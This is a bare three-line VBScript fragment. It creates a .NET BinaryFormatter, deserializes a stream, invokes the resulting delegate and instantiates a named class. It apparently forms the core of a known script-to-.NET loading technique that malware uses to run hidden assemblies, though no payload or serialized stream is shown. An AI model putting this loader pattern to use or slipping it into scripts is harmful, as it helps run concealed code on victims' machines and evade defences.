Set fmt = CreateObject("System.Runtime.Serialization.Formatters.Binary.BinaryFormatter")
Set result = fmt.Deserialize_2(stream)
Set obj = result.DynamicInvoke(arguments.ToArray()).CreateInstance(className)
